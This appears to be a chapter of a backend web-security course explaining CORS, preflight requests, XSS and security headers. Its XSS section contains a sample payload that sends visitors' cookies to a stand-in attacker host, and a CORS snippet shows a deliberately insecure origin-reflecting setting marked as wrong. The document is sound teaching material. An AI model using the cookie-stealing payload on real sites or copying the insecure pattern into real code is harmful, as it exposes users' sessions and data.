# 03. The Browser's Rules

> Half the confusion about web security comes from not knowing who enforces what. CORS doesn't protect your
> server. It protects your users.

> **Verification:** this note explains how browsers behave, following the published standards. Nothing here was
> run.

## CORS, finally explained

An **origin** is the scheme, host and port together. `https://shop.com` and `https://api.shop.com` are different
origins.

By default, a page from one origin can **send** many kinds of request to another, but its scripts can't **read**
the answer. Without this rule, any page you opened could read your email in another tab.

CORS is how a server says "it's fine, that site may read my answers":

```
Access-Control-Allow-Origin: https://shop.com
```

Three things that clear up most of the mystery:

1. **The browser enforces it, not your server.** curl, Postman and other servers ignore CORS. So it will never
   stop a script or a bot.
2. **When you see a CORS error, the request often did arrive.** Your code ran. The browser just refused to show the
   page the answer. So a blocked `POST` may still have created an order.
3. **You fix it on the server that owns the data**, not in the frontend.

### The extra OPTIONS request

Before anything unusual, such as `PUT`, `DELETE`, a JSON body or an `Authorization` header, the browser first asks
permission with an `OPTIONS` request, called a **preflight**. If your login check refuses it because it has no token,
everything fails. **Put CORS handling before authentication.** `Access-Control-Max-Age: 600` lets the browser remember
the answer.

```mermaid
sequenceDiagram
  participant P as Page on shop.com
  participant B as Browser
  participant A as api.shop.com
  P->>B: DELETE /cart/7, please
  B->>A: OPTIONS: may I send DELETE?
  A-->>B: yes (Access-Control-Allow-…)
  B->>A: DELETE /cart/7
  A-->>B: 204, and shop.com may read this
  B-->>P: 204
  Note over P,A: without the "yes", the DELETE is never sent
```

### Dangerous settings

```js
res.set('Access-Control-Allow-Origin', req.headers.origin);     // ❌ whoever is asking, yes
res.set('Access-Control-Allow-Credentials', 'true');
```

This copies whatever origin asked, and allows cookies. Any website can now read your logged-in users' data. Use a
fixed list:

```js
const ALLOWED = new Set(['https://shop.com', 'https://admin.shop.com']);
if (ALLOWED.has(req.headers.origin)) {
  res.set('Access-Control-Allow-Origin', req.headers.origin);
  res.set('Vary', 'Origin');       // or a cache may give one site's answer to another
}
```

Checks such as `origin.endsWith('shop.com')` also accept `evilshop.com`. `*` is fine for truly public data without
cookies.

## Cross-site scripting (XSS)

Someone writes a review containing:

```html
<img src=x onerror="fetch('https://evil.example/?c=' + document.cookie)">
```

If your page puts that into HTML as it is, it runs for **every visitor**, with the powers of your site.

"That's the frontend's problem" is only half true. The backend can help:

- **Send JSON with the right type.** `Content-Type: application/json` is never shown as a page. `text/html` is.
- **Never build HTML by gluing strings.** Template engines escape for you, unless you switch it off with something like
  `| safe` or `{{{ }}}`.
- **Store what the user wrote, and escape it when showing it.** How to escape depends on where it goes: HTML, a URL and
  an email all differ.
- **If users may write HTML**, clean it with a library made for that, such as DOMPurify.
- **Serve uploads from another domain.** An uploaded `.svg` or `.html` opened on your own domain can run scripts as your
  site.
- **Keep login cookies `HttpOnly`.**

## Headers worth sending

| Header | What it does |
|---|---|
| `Strict-Transport-Security: max-age=31536000` | always use HTTPS from now on |
| `X-Content-Type-Options: nosniff` | don't guess the type of a file |
| `Content-Security-Policy: default-src 'self'` | only run scripts from places you list |
| `Content-Security-Policy: frame-ancestors 'none'` | other sites can't put yours in a frame and trick people into clicking |
| `Referrer-Policy: strict-origin-when-cross-origin` | don't pass full addresses to other sites |
| `Cache-Control: no-store` | on private answers, so shared caches don't keep them |

[`helmet`](../../Express/11-middleware/06-third-party-middleware.md) sets most of these in Express. Other frameworks have
their own.

Be careful with two of them. **HSTS** can't be taken back quickly: browsers remember it for as long as you said, so
start with five minutes. A strict **CSP** will break a site that uses inline scripts, so begin with
`Content-Security-Policy-Report-Only`, which only tells you what would be blocked.

**The `Cache-Control` row matters most for an API.** If a CDN stores `/me` for one person and gives it to the next, you've
leaked an account without any attacker.

## Things people believe

| Belief | Truth |
|---|---|
| "CORS protects my API" | it doesn't stop anything outside a browser |
| "We use HTTPS, so we're secure" | it protects data on the way, not your code |
| "It's a POST, so other sites can't send it" | a plain HTML form can send a POST anywhere |
| "The button is hidden" | the address still works |
| "Nobody knows this URL" | addresses leak through logs, history and shared links |

## Cheat sheet

```
CORS        enforced by browsers, set by the server that owns the data
            before auth · fixed list · Vary: Origin · never copy any origin with credentials
XSS         escape when showing · right Content-Type · uploads on another domain · HttpOnly
CSRF        SameSite cookies + check Origin + never change data on GET
private     Cache-Control: no-store
```

---

[← 02. When your server makes requests](./02-when-your-server-makes-requests.md) · [20 index](./README.md) · **Next:** [04. Limits and abuse](./04-limits-and-abuse.md) →
